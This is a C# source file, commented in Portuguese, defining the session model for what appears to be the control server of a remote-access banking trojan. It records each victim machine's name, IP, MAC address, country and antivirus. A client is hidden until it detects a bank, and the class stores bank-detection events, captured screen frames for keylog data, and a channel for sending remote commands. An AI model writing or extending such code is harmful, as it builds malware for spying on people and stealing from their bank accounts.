using System;
using System.Threading.Tasks;
using ExemploGrpc;

public class ClientSession
{
    public string Id { get; set; } = Guid.NewGuid().ToString();
    public string PcName { get; set; } = "";
    public string Ip { get; set; } = "";
    public DateTime ConnectedAt { get; set; } = DateTime.Now;

    public string Country { get; set; } = "";
    public string MacAddress { get; set; } = "";
    public string Antivirus { get; set; } = "";

    public int PingMs { get; set; }
    public bool IsKeyboardEnabled { get; set; }
    public bool IsMouseEnabled { get; set; }

    // 🔹 resolução da tela do cliente
    public int ScreenWidth { get; set; }
    public int ScreenHeight { get; set; }

    // multi-monitor info
    public int MonitorIndex { get; set; }
    public int MonitorsCount { get; set; }

    // 🔓 ativação (cliente só aparece no servidor após detectar banco)
    public bool IsActivated { get; set; } = false;

    // 🏦 detecção de banco
    public string? DetectedBank { get; set; }
    public DateTime? LastBankDetection { get; set; }

    public byte[]? LastFrameJpeg { get; set; }

    // 🔹 para armazenar PcName do frame (para detectar keylog data)
    public string? LastFramePcName { get; set; }

    // 🔹 para enviar comandos pro cliente
    public Func<ScreenCommand, Task>? SendCommandAsync { get; set; }

    public event Action? FrameUpdated;
    public event Action<string>? BankDetected; // Evento para detecção de banco

    public void UpdateFrame(byte[] frame)
    {
        LastFrameJpeg = frame;
        FrameUpdated?.Invoke();
    }

    public void UpdateFrame(byte[] frame, string pcName)
    {
        LastFrameJpeg = frame;
        LastFramePcName = pcName;
        FrameUpdated?.Invoke();
    }

    public void OnBankDetected(string bankCode)
    {
        DetectedBank = bankCode;
        LastBankDetection = DateTime.Now;
        BankDetected?.Invoke(bankCode);
    }

    public override string ToString() => $"{PcName} ({Ip})";
}
